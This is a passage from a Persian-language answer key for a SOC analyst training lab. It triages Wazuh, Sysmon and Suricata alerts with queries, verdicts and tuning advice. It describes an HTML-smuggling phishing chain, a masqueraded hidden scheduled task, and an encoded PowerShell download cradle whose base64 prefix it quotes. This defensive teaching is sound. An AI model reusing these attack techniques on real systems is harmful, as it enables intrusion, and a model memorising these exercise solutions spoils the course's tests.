2. ‏base64 را دستی decode نکن. ‏4104 همان ثانیه متن واقعی را دارد (evidence ۲) : فهرست نرم‌افزارهای نصب‌شده از registry، خروجی در `C:\ProgramData\CorpIT\inv.csv`. هیچ شبکه، هیچ download، هیچ نوشتن در جای حساس.
3. منشأ task : ‏4698 در 2026-12-18 14:20:31 توسط `it.admin` (evidence ۳)، 30 دقیقه بعد از تأیید CHG-2026-045 (evidence ۴). متن Arguments با command line امروز یکی است.
4. ثبات : طول و اول و آخر base64 در سه روز یکی است (evidence ۵). اگر کسی متن task را عوض کرده بود، این‌جا معلوم می‌شد.
5. چک مکمل : هیچ child process ای از PID ‏7412 نیست، و هیچ Sysmon 3 از آن نیست. query :

```text
agent.name:WS02 and data.win.eventdata.parentProcessId:7412
agent.name:WS02 and data.win.system.eventID:3 and data.win.eventdata.processId:7412
```

جواب سؤال 3 : ‏WS01 در 2026-12-19 از template دوباره ساخته شد (بعد از T-1070). ‏task روی WS01 دیگر نیست. پس change کامل اجرا نمی‌شود. این یک یافته‌ی جانبی برای IT است، نه برای SOC.

‏verdict ‏: Benign True Positive.
دلیل : همان رفتاری که rule برایش نوشته شده رخ داده، ولی مجاز است، با change، نویسنده‌ی معلوم و محتوای decode‌شده‌ی بی‌خطر.

ریشه : اسکریپت IT با `-EncodedCommand` و `-ExecutionPolicy Bypass` نوشته شده. این شکل اجرای مهاجم است، و rule ‏101705 درست تشخیصش داده.
‏ATT&CK : هیچ، چون فعالیت مخرب نیست. اگر بخواهی رفتار را برچسب بزنی : T1059.001 و T1053.005، بدون نیت مخرب.

اقدام :

- بستن با ارجاع به CHG-2026-045 و 4698 و 4104.
- دو ticket قبلی شب را با همین evidence دوباره مستند کن. «IT script» بدون evidence، بستن نیست.
- درخواست به IT : اسکریپت را به یک فایل `.ps1` امضاشده تبدیل کنند و با `-File` اجرا کنند. encoded فقط وقتی لازم است که quoting مشکل دارد، و این‌جا ندارد.
- درخواست tuning : rule ‏101800 در `L1-08-wazuh-rules.xml`. استثنا روی **کل** command line دقیق، به‌علاوه‌ی user ‏SYSTEM و parent ‏Schedule. با level 3 می‌ماند تا هنوز قابل جست‌وجو باشد.

‏tuning ای که نمی‌خواهی : استثنا روی «parent = Schedule» یا «user = SYSTEM». persistence ‏T-1052 در L1-05 و T-1070 در L1-07 هر دو از Task Scheduler اجرا شدند. چنین استثنایی دقیقاً همان چیزی را کور می‌کند که rule برایش هست.

‏detection : درست کار کرد. چیزی که کم بود فرایند بود، نه rule.

درس :
‏junior اول base64 را در یک سایت آنلاین decode می‌کند، که هم وقت می‌برد و هم ممکن است داده‌ی داخلی را بیرون بفرستد.
‏senior اول 4104 و 4698 را می‌خواند و command line امروز را با روزهای قبل مقایسه می‌کند.
درس در یک خط : BTP با evidence بسته می‌شود، و استثنا روی چیزی نوشته می‌شود که مهاجم نمی‌تواند تقلید کند.

### پاسخ T-1081 : ‏feed ‏A می‌گوید Cobalt Strike

قدم‌های بررسی :

1. ‏FW01 : اتصال بلاک شده. هیچ بسته‌ای بیرون نرفته. این خودش حکم نیست، فقط اثر را محدود می‌کند.
2. کدام process؟ Sysmon 22 درست قبل از block : ‏`OfficeClickToRun.exe` به‌عنوان SYSTEM، نام `officecdn.microsoft.com`، با CNAME به یک CDN که به 203.0.113.80 رسیده (evidence ۳). این سرویس به‌روزرسانی Office است.
3. سابقه : 41 اتصال از WS01 از 2026-12-08، یعنی 12 روز قبل از این‌که feed این IP را ببیند (evidence ۴).
4. خود گزارش را بخوان، نه CSV را : ‏VendorX صریحاً نوشته IP‌ها edge مشترک CDN‌اند و detection باید روی Host header و JA4 باشد (evidence ۲). ‏pipeline ‏export، IP را از متن جدا کرده و context را دور ریخته.
5. ‏enrichment : ‏RIOT، تگ cdn، VT 1/66 (evidence ۵). با گزارش جور است.

‏verdict ‏: False Positive.
دلیل : rule درست کار کرد، ولی ورودی‌اش غلط است. IOC یک edge مشترک CDN است و تنها ترافیک lab به آن، به‌روزرسانی Office است با سابقه‌ی قبل از گزارش.

ریشه : کیفیت IOC. منبع خوب، ولی indicator اتمیک بدون context.
‏ATT&CK : هیچ برای این alert. خود گزارش به T1090.004 ‏(Proxy: Domain Fronting) اشاره دارد.

جواب به SOC lead :

```text
T-1081: False Positive. No block, no isolation.
- The VendorX report itself says 203.0.113.80 is a shared CDN edge; detection must use the Host header cdn-telemetry-west.example.
- WS01 traffic to this IP = OfficeClickToRun (officecdn.microsoft.com), seen since 2026-12-08, before the report.
- Blocking it would break Office updates for every client behind that CDN in an environment with egress.
Actions: IP to allowlist with expiry, feed parser fix requested, Host/SNI detection added in SO.
```

اقدام :

- ‏allowlist ‏203.0.113.80 و 203.0.113.81 با ticket و تاریخ بازبینی، همان روش T-1060.
- درخواست به مالک feed (L2) : IP‌هایی که گزارش «CDN edge» یا «domain fronting» خوانده، به list ‏`low` بروند. همان سوئیچ `--demote` ‏L1-06 با الگوی `domain fronting`.
- ‏detection درست : یک rule ‏Suricata روی `http.host` و یک روی `tls.sni` برای `cdn-telemetry-west.example`. در lab بی‌اینترنت این rule‌ها فقط درخواست DNS و تلاش اول را می‌بینند. در محیط با egress، Host header داخل TLS دیده نمی‌شود؛ آن‌جا JA4 یا proxy با TLS inspection لازم است. این محدودیت را در ticket بنویس.

‏TLP:AMBER : گزارش و IOC‌هایش را در کانال عمومی، گزارش برای مشتری دیگر یا lookup عمومی‌ای که محتوا را نگه می‌دارد نگذار. ‏VirusTotal ‏lookup یک IP مشکلی ندارد، ولی آپلود متن گزارش ممنوع است.

‏detection : ‏rule درست fire کرد. مشکل در feed بود.

درس :
‏junior به برچسب منبع اعتماد می‌کند : «A است، پس درست است».
‏senior اول می‌پرسد IOC از کدام جمله‌ی گزارش آمده و آن جمله دقیقاً چه ادعایی می‌کند.
درس در یک خط : منبع خوب هم IOC بد می‌دهد وقتی context حذف شود؛ گزارش را بخوان، نه CSV را.

### پاسخ T-1082 : ‏Suricata روی سرور update داخلی

قدم‌های بررسی :

1. ‏rule‌ها را بخوان : 1050004 هر User-Agent ‏`WindowsPowerShell/` را می‌گیرد، 1050005 هر URI که به `.ps1` تمام شود. هر دو `$HOME_NET any -> any any` هستند، پس ترافیک داخلی هم fire می‌کند.
2. ‏Zeek : یک GET، پاسخ 200، 3412 بایت (evidence ۱).
3. ‏Sysmon روی WS01 : ‏SYSTEM، parent ‏Schedule، همان اسکریپت change (evidence ۳).
4. ‏integrity : ‏SHA1 فایلی که WS01 گرفت (evidence ۲ از Zeek) با SHA1 فایل روی mirror یکی است (evidence ۴). یعنی آنچه رفت همان است که روی سرور است.
5. ‏change ‏CHG-2026-044 این را پوشش می‌دهد.

جواب سؤال 2 : ‏WS02 از دوشنبه 10:34 ‏isolate است (T-1087). ‏`L1-07-Set-HostIsolation.ps1` فقط Wazuh و DC را باز می‌گذارد. پس task امروز WS02 به 10.10.10.30:8080 نمی‌رسد. دیروز در nginx log هر دو host هستند.
جواب سؤال 3 : ‏100510 فقط پورت 80 و 443 را می‌گیرد. این mirror روی 8080 است.

‏verdict ‏: Benign True Positive.
دلیل : رفتار واقعی است و rule درست دیده، ولی کار تأییدشده‌ی IT است و فایل دریافتی همان فایل منتشرشده است.

ریسک واقعی (سؤال 4) :
گروه `analysts` روی `/srv/maint` حق نوشتن دارد. یعنی هر کس از تحلیل‌گرها، یا هر کس که یکی از این حساب‌ها را بگیرد، می‌تواند اسکریپتی بگذارد که فردا ساعت 06:00 روی همه‌ی workstation‌ها با SYSTEM اجرا شود.
‏SHA1 از manifest کمکی نمی‌کند، چون manifest هم کنار همان فایل است و همان گروه می‌نویسدش.
‏HTTP بی‌رمز است. هر کس روی LAN بتواند پاسخ را دستکاری کند، کد را عوض کرده است.
یعنی ماشین تحلیل SOC، که PCAP و نمونه روی آن باز می‌شود، حالا یک سرور توزیع کد با اثر کل دامنه است. این مرز را نباید قاطی کرد.

اقدام :

- بستن به‌عنوان BTP با ارجاع به change و مقایسه‌ی hash.
- درخواست رفع ریشه به IT و Tier 2 : mirror به یک host جدا؛ HTTPS؛ اسکریپت امضاشده و چک `Get-AuthenticodeSignature` قبل از اجرا؛ نوشتن فقط برای یک حساب deploy؛ manifest امضاشده یا خارج از دسترس نویسنده‌ی فایل.
- ‏tuning : `L1-08-threshold.conf`. ‏suppress ‏by_dst برای 10.10.10.30 فقط روی 1050004، با تاریخ انقضا. ‏1050005 را suppress نکن؛ با threshold ‏limit یک alert در روز برای این مقصد نگهش دار تا اگر نام فایل یا ساعت عوض شد، دیده شود. انقضا : 2027-01-22، یا زودتر وقتی mirror جابه‌جا شد.

‏detection : درست کار کرد. ‏SO به Wazuh وصل نیست، پس این alert سه روز در کنسول SO مانده بود. این همان محدودیت 4 as-built است.

درس :
‏junior یا بی‌دلیل می‌بندد («داخلی است») یا همه چیز را suppress می‌کند.
‏senior اول hash آنچه رفت را با آنچه باید می‌رفت مقایسه می‌کند، بعد می‌پرسد چه کسی می‌تواند آن فایل را عوض کند.
درس در یک خط : در BTP‌های توزیع کد، سؤال «مجاز است؟» نیمی از کار است؛ نیم دیگر «چه کسی می‌تواند این را خراب کند؟» است.

### پاسخ T-1083 : ‏DNS به دامنه‌ی تازه ثبت‌شده

قدم‌های بررسی :

1. ‏NRD یک ویژگی است، نه حکم. ‏confidence 30 و list ‏low. وزنش «ارزش نگاه کردن دارد» است.
2. چه کسی و چطور : ‏msedge.exe با کاربر m.ahmadi (evidence ۲). یعنی کاربر روی چیزی کلیک کرده یا صفحه‌ای باز کرده.
3. از کجا : email ‏HR ساعت 10:02، 29 دقیقه قبل (evidence ۴). پیوند به همین دامنه اشاره دارد (evidence ۶).
4. ‏email از کجا آمده : فقط `STOREDRIVER`، ‏ClientHostname ‏EX01. هیچ ‏RECEIVE ‏SMTP بیرونی نیست. یعنی از داخل یک mailbox داخلی فرستاده شده، نه از اینترنت.
5. اثر : ‏FW01 اتصال را بلاک کرده (evidence ۳). در lab صفحه باز نشده و credential ای وارد نشده.
6. ‏RDAP : ‏10 روز قبل ثبت شده. با یک پورتال تازه‌ی vendor جور است، و با phishing هم جور است.
7. قدم تعیین‌کننده : تأیید خارج از کانال. به مدیر HR تلفن کن، نه reply به email. بپرس آیا این پورتال و این دامنه را خودشان فرستاده‌اند و vendor کیست.

‏verdict ‏:

- اگر HR تلفنی تأیید کرد و دامنه در قرارداد یا ticket خرید vendor هست : Benign True Positive.
- اگر تأیید نشد : True Positive احتمالی برای حساب `l.heidari`، یعنی حساب داخلی compromise‌شده که phishing داخلی می‌فرستد. فوری escalate.

جواب سؤال 3 : ‏email از mailbox داخلی است، پس SPF و DKIM بیرونی مطرح نیستند و نشانه‌های رایج phishing بیرونی را ندارد.
همین خطرناک است : phishing داخلی از حساب گرفته‌شده دقیقاً همین شکل را دارد.
فرق را فقط دو چیز می‌گوید : تأیید صاحب حساب از کانال دیگر، و رفتار حساب `l.heidari` (‏logon از host و IP معمول؟ ‏4624 از منبع ناشناس؟ قاعده‌ی inbox جدید؟).

‏query برای رفتار حساب :

```text
data.win.eventdata.targetUserName:l.heidari and data.win.system.eventID:(4624 or 4625 or 4648)   (7 days)
```

ریشه، در حالت BTP : یک vendor تازه، یک دامنه‌ی تازه، و یک اعلام داخلی بدون هماهنگی با IT و SOC.
‏ATT&CK : هیچ در حالت BTP.

اقدام :

- با تأیید HR : بستن، با ثبت نام و زمان تماس.
- درخواست به HR و IT : پورتال‌های vendor با SSO سازمان، نه password جدا. اعلام دامنه‌ی جدید به SOC قبل از ارسال email.
- یک فهرست «دامنه‌ی تأییدشده‌ی جدید» با انقضای 60 روز، که alert ‏NRD را به level 3 ببرد. فقط بعد از تأیید، نه قبل.

‏detection : درست کار کرد، و level 5 برایش درست است. ‏NRD تنها، صف را پر می‌کند.

درس :
‏junior یا «دامنه‌ی تازه = phishing» می‌گوید و حساب HR را قفل می‌کند، یا «از HR آمده = امن» و می‌بندد.
‏senior اول می‌پرسد email از کجا وارد سیستم شده، و بعد ادعا را از کانالی تأیید می‌کند که مهاجم کنترلش نمی‌کند.
درس در یک خط : تازه بودن دامنه سؤال است، نه جواب؛ جواب را تلفن می‌دهد، نه email.

### پاسخ T-1084 : ‏Impossible travel برای مشتری

قدم‌های بررسی :

1. ‏device : هر سه sign-in از یک `deviceId`، یک نام دستگاه، compliant (evidence ۱). مهاجمی که فقط password یا token دزدیده، معمولاً از دستگاه خودش می‌آید و این شناسه را ندارد.
2. ترتیب : ‏Tehran، بعد Frankfurt در 16 دقیقه، بعد دوباره Tehran. رفت و برگشت روی یک دستگاه، الگوی روشن و خاموش کردن VPN است.
3. ‏MFA : اولی با MFA، دو تای بعد `singleFactorAuthentication`. یعنی session یا token همان دستگاه دوباره استفاده شده. با یک دستگاه ثابت جور است. ولی token theft هم همین را نشان می‌دهد، اگر deviceId جعل یا کپی نشده باشد. پس به‌تنهایی کافی نیست.
4. ‏IP دوم : تگ `vpn`، پورت‌های 1194 و 51820، hostname یک provider ‏VPN، data center (evidence ۲).
5. بعد از sign-in : هیچ inbox rule، forwarding، دسترسی mailbox یا consent جدید (evidence ۳). کار عادی sync.
6. تأیید با کاربر، تلفنی : «آیا امروز ساعت 06:00 روی لپ‌تاپ VPN روشن کردی؟»

سه نشانه به نفع benign : یک deviceId ثابت و compliant؛ IP با تگ VPN تجاری؛ نبود هیچ فعالیت post-compromise.
چیزی که باید تأیید شود : خود کاربر. تا آن موقع verdict موقت است.

‏verdict ‏: Benign True Positive، به شرط تأیید کاربر.
‏rule درست دید که login از دو جای دور آمده. علت مخرب نبود.
ولی BTP اینجا یک نقض policy هم هست : ‏IT-POL-07.

ریشه : ‏VPN شخصی روی لپ‌تاپ شرکت. در ایران به‌خاطر فیلترینگ بسیار رایج است و impossible travel را پر از BTP می‌کند.
‏ATT&CK : هیچ. اگر TP بود : T1078.004 ‏(Cloud Accounts) و احتمالاً T1550.004 ‏(Web Session Cookie).

اقدامی که نمی‌کنی : ‏reset password و revoke ‏session قبل از تأیید.
دلیل : یک کاربر واقعی را وسط کار قطع می‌کند، و اگر واقعاً حمله بود، مهاجم را خبردار می‌کند بی‌آن‌که scope را بدانی. وقتی device و audit log تمیز است، تماس تلفنی ده دقیقه طول می‌کشد.
استثنا : اگر deviceId متفاوت بود یا inbox rule تازه دیدی، همان لحظه revoke و escalate به مشتری.

پیشنهاد به مشتری :

- یک Conditional Access برای دستگاه : دسترسی فقط از دستگاه compliant. این impossible travel را بی‌اثر نمی‌کند، ولی ارزش token دزدیده را پایین می‌آورد.
- ‏VPN شرکت با egress ثابت و ثبت آن IP به‌عنوان named location. ‏alert‌های VPN شرکت کم می‌شوند و VPN شخصی دیده می‌ماند.
- آموزش و enforcement ‏IT-POL-07. در عمل : یک فهرست ASN‌های VPN تجاری، فقط برای امتیاز ریسک، نه block کور.
- کور نشدن : سطح alert را برای «همان deviceId» پایین بیاور، نه کل detection را.

‏detection : درست کار کرد. مشکلش نرخ BTP است.

درس :
‏junior یا روی اسم alert مستقیم reset می‌کند، یا «همه VPN دارند» می‌گوید و می‌بندد.
‏senior اول deviceId و فعالیت بعد از sign-in را نگاه می‌کند، بعد تلفن می‌زند.
درس در یک خط : در impossible travel، فاصله‌ی جغرافیایی سؤال را می‌سازد؛ دستگاه و رفتار بعدی جواب را می‌دهند.

### پاسخ T-1085 : ‏logon موفق بعد از شکست‌ها، از اسکنر

قدم‌های بررسی :

1. ‏rule ‏101210 را بخوان (L1-02) : هر 4624 نوع 3 یا 10 از همان `ipAddress` تا 300 ثانیه بعد از 60204. ‏**نام کاربر را مقایسه نمی‌کند.**
2. شکست‌ها : هر هشت تا برای `Guest`، با subStatus ‏`0xc0000072`، یعنی حساب disabled (evidence ۱). کسی password ‏`svc-vulnscan` را حدس نزده.
3. موفقیت : ‏`svc-vulnscan`، حساب مخصوص اسکنر، با credential درست (evidence ۲). ‏session شش ثانیه.
4. منشأ : روی SRV-LNX01، cron ‏`soc`، اسکریپت scan، nmap با script‌های SMB و همین حساب (evidence ۳). کتابخانه‌ی SMB در Nmap برای بعضی script‌ها حساب guest را هم امتحان می‌کند؛ رفتار دقیق به نسخه و `--script-args` بستگی دارد.
5. پنجره : 05:41 یکشنبه، داخل 05:30 تا 06:30 ‏CHG-2026-031، با CHG-2026-047.
6. ‏scope : این حساب در هفت روز فقط از 10.10.10.30 استفاده شده (evidence ۴).

‏verdict ‏: False Positive.
دلیل با تعریف L1-01 : ‏rule ‏101210 ادعا می‌کند «password guessing به logon موفق رسید». این اتفاق نیفتاده. شکست‌ها برای یک حساب و موفقیت برای حسابی دیگر بود. فعالیت اسکنر واقعی و مجاز است، ولی آن چیزی نیست که rule ادعا کرده.
اگر rule فقط می‌گفت «اسکنر logon کرد»، BTP بود. این تفاوت مهم است، چون درمان FP اصلاح rule است و درمان BTP استثنا.

ریشه : منطق rule ‏101210 خیلی باز است. با هر منبعی که چند حساب مختلف را امتحان کند و بعد با یک حساب درست وارد شود، fire می‌کند : اسکنر، ابزار مدیریت، حتی سرور RDS.
‏ATT&CK : هیچ.

اقدام :

- بستن هر دو (WS01 و WS02) با evidence و ارجاع به هر دو change.
- درخواست اصلاح rule، در `L1-08-wazuh-rules.xml` :
  - ‏101802 : همان correlation، ولی با `same_field` روی `targetUserName` هم. یعنی موفقیت برای همان حسابی که شکست خورده.
  - ‏101801 : فرزند 101210 برای منبع 10.10.10.30 و حساب `svc-vulnscan`، فقط یکشنبه 05:30 تا 06:30، با level 3.
- ‏101210 را حذف نکن. مالکش L1-02 است. بعد از دو هفته که 101802 تست شد، Tier 2 تصمیم می‌گیرد.

ریسک حساب `svc-vulnscan` (سؤال 4) :
این حساب روی همه‌ی workstation‌ها admin محلی است و password اش در یک فایل روی SRV-LNX01 است. هر کس SRV-LNX01 را بگیرد، روی همه‌ی کلاینت‌ها admin است.
پایش : rule ‏101803، هر 4624 برای `svc-vulnscan` از IP ای جز 10.10.10.30 یا بیرون از پنجره‌ی scan، level 12.
سخت‌سازی پیشنهادی : مجوز «Deny log on locally» و «Deny log on through Remote Desktop Services» برای این حساب، فایل password با دسترسی فقط root، و ترجیحاً gMSA یا یک credential vault به‌جای فایل.

‏detection : ‏rule fire کرد، ولی باید نمی‌کرد. اصلاح منطق، نه استثنای کور.

درس :
‏junior می‌بیند «منبع اسکنر خودمان است» و BTP می‌زند، یا می‌بیند «brute force موفق» و SRV-LNX01 را آلوده اعلام می‌کند.
‏senior اول نام کاربرِ شکست‌ها را با نام کاربرِ موفقیت مقایسه می‌کند.
درس در یک خط : قبل از هر verdict بپرس ادعای دقیق rule چیست، و کدام بخشش واقعاً در log هست.

### پاسخ T-1086 : ‏svc-backup از یک workstation

قدم‌های بررسی :

1. «همان همیشگی» را با الگوی ثبت‌شده مقایسه کن. الگو : فقط از 10.10.10.30، ساعت 05:12. امروز : از 10.10.10.21، ‏WS01، ساعت 04:41. دو فرق، پس همان نیست.
2. ‏job واقعی امروز سالم است : 4624 از 10.10.10.30 در 05:12:02 (evidence ۲). پس credential روی SRV-LNX01 درست به‌روز شده.
3. ‏password کی عوض شد؟ ‏2026-12-20 09:15 ‏(4724، CHG-2026-048).
4. چه چیزی روی WS01 حساب را می‌شناسد؟ evidence ۴ : ‏`it.admin` در session کاربر از `\\10.10.10.10\Backup$` بازیابی کرده. evidence ۵ : drive ‏`Z:` پایدار با `UserName CORP\svc-backup` در profile ‏m.ahmadi.
5. زمان : ‏m.ahmadi ساعت 04:41:05 وارد شد (evidence ۶). هفت ثانیه بعد اولین شکست. Windows درایو پایدار را در logon دوباره وصل می‌کند و با credential ذخیره‌شده‌ی قدیمی شکست می‌خورد.
6. ‏NTLM و workstation ‏`WS01` با اتصال به IP جور است. وصل شدن با IP به‌جای نام، Kerberos را دور می‌زند.
7. هیچ 4624 موفق برای svc-backup از 10.10.10.21 در 24 ساعت نیست.

‏verdict ‏: Benign True Positive برای شکست‌ها.
‏rule درست دید : چند شکست پشت سر هم. علت مخرب نیست : credential کهنه.

ریشه : در بازسازی WS01، ‏`it.admin` با حساب سرویس در session کاربر یک drive پایدار ساخت. دو روز بعد password در CHG-2026-048 عوض شد و این mapping کسی یادش نبود.
‏ATT&CK : هیچ.

یافته‌ی جدی کنار آن (سؤال 3) :
‏credential یک حساب سرویس با دسترسی به share پشتیبان، در profile یک کاربر عادی، روی همان workstation که سه روز پیش در T-1070 آلوده بود.
‏Windows برای `/user` با password، credential را در Credential Manager کاربر نگه می‌دارد. هر بدافزاری که در session ‏m.ahmadi اجرا شود، می‌تواند آن را با DPAPI کاربر بخواند.
‏password ذخیره‌شده الان کهنه است، پس خود آن دیگر کار نمی‌کند. ولی همان کار دیروز با password جدید هم ممکن بود. مشکل روش است.
‏share پشتیبان، هدف اول ransomware است.

اقدام :

- بستن alert به‌عنوان BTP، ولی با یک ticket جدا برای یافته، escalate به Tier 2 و IT.
- پیشنهاد به IT، با حضور کاربر : `net use Z: /delete` و `cmdkey /delete:10.10.10.10` در session ‏m.ahmadi. بعد چک کن 4625 از WS01 قطع شده.
- قاعده برای IT : هیچ credential سرویسی در session کاربر. بازیابی فایل با حساب IT و کپی به پوشه‌ی کاربر.

جواب سؤال 4 : با lockout threshold، این نه شکست در چند دقیقه حساب را قفل می‌کرد (4740). ‏job ساعت 05:12 شکست می‌خورد و پشتیبان شب از دست می‌رفت. شکایت بعدی «backup fail شده» بود، نه alert امنیتی.

‏detection که از روز اول می‌گرفت : rule ‏101804 در `L1-08-wazuh-rules.xml`. هر logon موفق یا ناموفق `svc-backup` که منبعش 10.10.10.30 نباشد، level 10. همان DQL سؤال 13 فصل L1-01، این‌بار به‌شکل rule.

درس :
‏junior از روی نام حساب تصمیم می‌گیرد : «svc-backup است، همیشه همین است».
‏senior اول منبع و ساعت را با الگوی مورد انتظار مقایسه می‌کند. الگوی دقیق در L1-01 برای همین نوشته شد.
درس در یک خط : یک BTP تکراری فقط وقتی «همان» است که منبع، ساعت و تعداد همان باشند؛ وگرنه ticket تازه است.

### پاسخ T-1087 : ‏HTML attachment و mshta

قدم‌های بررسی :

1. ‏alert : ‏mshta یک `.hta` را از داخل یک ZIP در Temp اجرا کرده، با parent ‏explorer. یعنی کاربر در Explorer روی فایل داخل ZIP دوبار کلیک کرده.
2. مسیر برگشت : ZIP در Downloads با ZoneId=3، ساخته‌شده توسط msedge (evidence ۳). ‏msedge از Outlook باز شده و فایل HTML در `Content.Outlook` بوده. پس attachment email است.
3. ‏attachment : ‏HTML smuggling کلاسیک. base64 داخل صفحه، `Blob`، و `a.download` با `click()` (evidence ۲). فایل در مرورگر ساخته می‌شود و هیچ gateway‌ای ZIP را در ترافیک نمی‌بیند.
4. ‏email : از دامنه‌ی بیرونی `vendor-remit.example`، با SPF و DKIM و DMARC ‏pass. یعنی دامنه مال خود مهاجم است، نه جعل. pass بودن احراز هویت یعنی «فرستنده همان دامنه است»، نه «فرستنده امن است» (L1-04).
5. بعد از mshta : ‏PowerShell پنهان با `-enc` و اتصال به 10.10.99.5:8080 (evidence ۳). موفقیت اجرای کد ثابت است.
6. ‏scope : سه گیرنده. WS01 هیچ اثری ندارد (evidence ۴). ‏a.rezaei در lab host ندارد : «not checked, no endpoint telemetry».

‏verdict ‏: True Positive. ‏severity ‏P1 برای WS02، چون کد اجرا شده و C2 اتصال گرفته.

زنجیره :

| زمان | قدم | ATT&CK v20.1 |
|---|---|---|
| 09:58:40 | تحویل email با attachment ‏HTML | ‏T1566.001 Spearphishing Attachment |
| 10:21:09 | ساخت ZIP در مرورگر با Blob | ‏T1027.006 HTML Smuggling ‏(TA0005) |
| 10:21:31 | کاربر .hta را اجرا می‌کند | ‏T1204.002 Malicious File |
| 10:21:31 | ‏mshta | ‏T1218.005 Mshta |
| 10:21:33 | ‏PowerShell پنهان و رمزشده | ‏T1059.001، T1027.010 |
| 10:21:33 | اتصال به 10.10.99.5:8080 | ‏T1071.001، T1105 |
| 10:21:36 | ‏task پنهان | ‏T1053.005 (ticket ‏T-1088) |

نقش MotW (سؤال 5) : ‏ZIP ‏ZoneId=3 گرفت. Explorer در استخراج داخلی معمولاً MotW را به فایل‌های داخل ZIP منتقل می‌کند. پس .hta هم MotW داشت و Windows برایش هشدار «Open File - Security Warning» نشان می‌دهد. کاربر رد شد.
یعنی MotW این‌جا کار کرد، ولی MotW فقط یک هشدار است، نه block. اگر ZIP با ابزار بیرونی‌ای باز می‌شد که MotW را منتقل نمی‌کند، همین هشدار هم نبود. (T1553.005)

‏containment در اختیار Tier 1 :

- ‏isolate ‏WS02 با `L1-07-Set-HostIsolation.ps1`، همان دقیقه. در این پرونده 10:34 انجام شد.
- ‏ticket ‏T-1088 را با این ticket یکی کن. یک حادثه است، یک مالک.
- ‏escalate به b.tehrani، ‏P1.

پیشنهاد برای Tier 2 :

- حذف email از سه mailbox با `L1-04-Remove-PhishingMessage.ps1`، بعد از export شاهد.
- ‏transport rule روی EX01 برای دامنه‌ی `vendor-remit.example` و IP فرستنده‌ی 192.0.2.61.
- ‏reset password ‏s.rahimi از یک دستگاه تمیز، چون کد در session او اجرا شده.
- ‏block ‏10.10.99.5 روی MikroTik برای خروجی از LAN. (در lab : این همان segment مهاجم است.)
- ‏memory capture قبل از هر reboot (L2-03).
- هشدار به a.rezaei و m.ahmadi که attachment را باز نکنند.

‏detection : ‏101411 درست و سریع گرفت. ‏101712 هم با همین event جور است. شکاف : attachment ‏HTML از یک دامنه‌ی بیرونی تازه به EX01 رسید. در محیط واقعی، بلاک یا قرنطینه‌ی attachment ‏`.html` و `.htm` از بیرون، کم‌هزینه‌ترین کنترل است.

درس :
‏junior از ‏`spf=pass` نتیجه می‌گیرد email سالم است، یا فقط WS02 را می‌بیند.
‏senior اول زنجیره را از mshta به عقب تا email می‌برد و بلافاصله فهرست گیرنده‌ها را می‌گیرد.
درس در یک خط : در phishing، اولین سؤال بعد از «اجرا شد؟» این است : «چه کسی دیگر همین email را گرفت؟»

### پاسخ T-1088 : ‏task جدید روی WS02

قدم‌های بررسی :

1. ‏4698 را کامل بخوان (evidence ۱). سه نشانه‌ی جعل : ‏Author ‏«Microsoft Corporation» در task ای که کاربر عادی ساخته؛ مسیر و نام شبیه task واقعی `\Microsoft\Windows\WindowsColorSystem\Calibration Loader`؛ و `Hidden=true`.
2. ‏action : ‏PowerShell پنهان با `-enc`. ‏base64 با `SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA` شروع می‌شود، یعنی `IEX (New-Object`. یک download cradle.
3. ‏trigger : هر logon کاربر، و هر 20 دقیقه. ماندگاری کامل.
4. چه کسی ساخت؟ ‏4104 و 4103 (evidence ۳) : ‏`Register-ScheduledTask` از داخل PowerShell. پس هیچ `schtasks.exe` ای اجرا نشده.
5. اجرای اول در 10:41:36، بعد از isolation : ‏4104 همان cradle، و خطای اتصال در 4100 (evidence ۴). isolation کار کرد.
6. منشأ : همان ثانیه‌ها روی WS02، ‏PowerShell با parent ‏mshta.exe. query :

```text
agent.name:WS02 and data.win.system.eventID:1 and data.win.eventdata.image:*powershell.exe and timestamp >= "2026-12-21T10:15:00"
```

نتیجه، ‏10:21:33، ‏PowerShell با parent ‏`C:\Windows\SysWOW64\mshta.exe`. یعنی ticket ‏T-1087.

جواب سؤال 2 : ‏task را می‌شود با `schtasks.exe`، با cmdlet‌های ScheduledTasks، با COM ‏(`Schedule.Service`) یا با نوشتن مستقیم در registry و پوشه‌ی Tasks ساخت. فقط اولی process ‏`schtasks.exe` دارد.
صفر بودن آن query یعنی «با schtasks نساخته»، نه «task ای ساخته نشده». ‏4698 و Sysmon 11 روی `C:\Windows\System32\Tasks` منبع درست‌اند، چون نوشتن واقعی را Task Scheduler service انجام می‌دهد.

‏verdict ‏: True Positive. همان حادثه‌ی T-1087.

ریشه و زنجیره :
‏T1053.005 Scheduled Task (persistence)، T1036.004 Masquerade Task or Service، T1564.003 Hidden Window برای `-w hidden`، T1059.001 PowerShell، T1027.010 Command Obfuscation، T1105 Ingress Tool Transfer برای cradle.

با task چه می‌کنی :

- ‏Tier 1 : هیچ تغییری روی task. فقط ثبت و merge با T-1087.
- پیشنهاد برای Tier 2، به ترتیب : `Export-ScheduledTask` به پوشه‌ی case، بعد `Disable-ScheduledTask`. همان روش T-1070.
- حذف نکن. ‏XML ‏task، ‏StartBoundary و Author جزو evidence‌اند. حذف قبل از export، تنها نسخه‌ی کامل را از بین می‌برد.
- بعد از disable، کل host را برای persistence دیگر بگرد : `L1-07-Get-PersistenceSnapshot.ps1`. مهاجمی که یک task گذاشته، ممکن است Run key هم گذاشته باشد.

‏detection : ‏101726 درست گرفت. ‏101733 و 101727 هم شاهد مستقل دادند. شکاف فرایندی : دو ticket هم‌زمان روی یک host به دو تحلیل‌گر رفت.
پیشنهاد : در صف، alert‌های هم‌host در 5 دقیقه کنار هم نمایش داده شوند، یا یک rule همبستگی ساده روی `win.system.computer`.

درس :
‏junior دنبال `schtasks.exe` می‌گردد و چون پیدا نمی‌کند، به FP مشکوک می‌شود. یا task را فوراً پاک می‌کند تا «تمیز» شود.
‏senior اول 4698 را کامل می‌خواند و بعد ticket‌های دیگر همان host در همان دقیقه را.
درس در یک خط : نبودنِ یک ابزار در process tree یعنی مهاجم راه دیگری رفته، نه این‌که اتفاقی نیفتاده.

### پاسخ T-1089 : ‏honeytoken در شب

قدم‌های بررسی :

1. ‏honeytoken را بفهم : `svc-backup-old` هیچ کاربرد مشروعی ندارد و فقط در AD هست. هر تماسی با آن یعنی کسی فهرست حساب‌ها را از AD گرفته است.
2. آیا هدف خاص بود یا بخشی از چیزی بزرگ‌تر؟ ‏4776 با workstation ‏`KALI` در وسط یک spray است (evidence ۱ و ۲) : 30 حساب، هر کدام یک بار، حدود هر 104 ثانیه. ‏T1110.003.
